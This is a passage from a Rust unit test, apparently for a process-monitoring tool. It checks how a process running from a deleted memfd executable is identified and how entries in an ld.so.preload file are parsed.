        assert!(!s.counts());
        s.exe = Some("/memfd:x (deleted)".into());
        assert_eq!(s.identity(), "name:x");
        let dir = tempfile::tempdir().unwrap();
        let f = dir.path().join("ld.so.preload");
        std::fs::write(&f, "# none\n/lib/a.so  /lib/b.so\n").unwrap();
        assert_eq!(preload_file(&f), ["/lib/a.so", "/lib/b.so"]);
        assert!(preload_file(&dir.path().join("missing")).is_empty());
    }
}
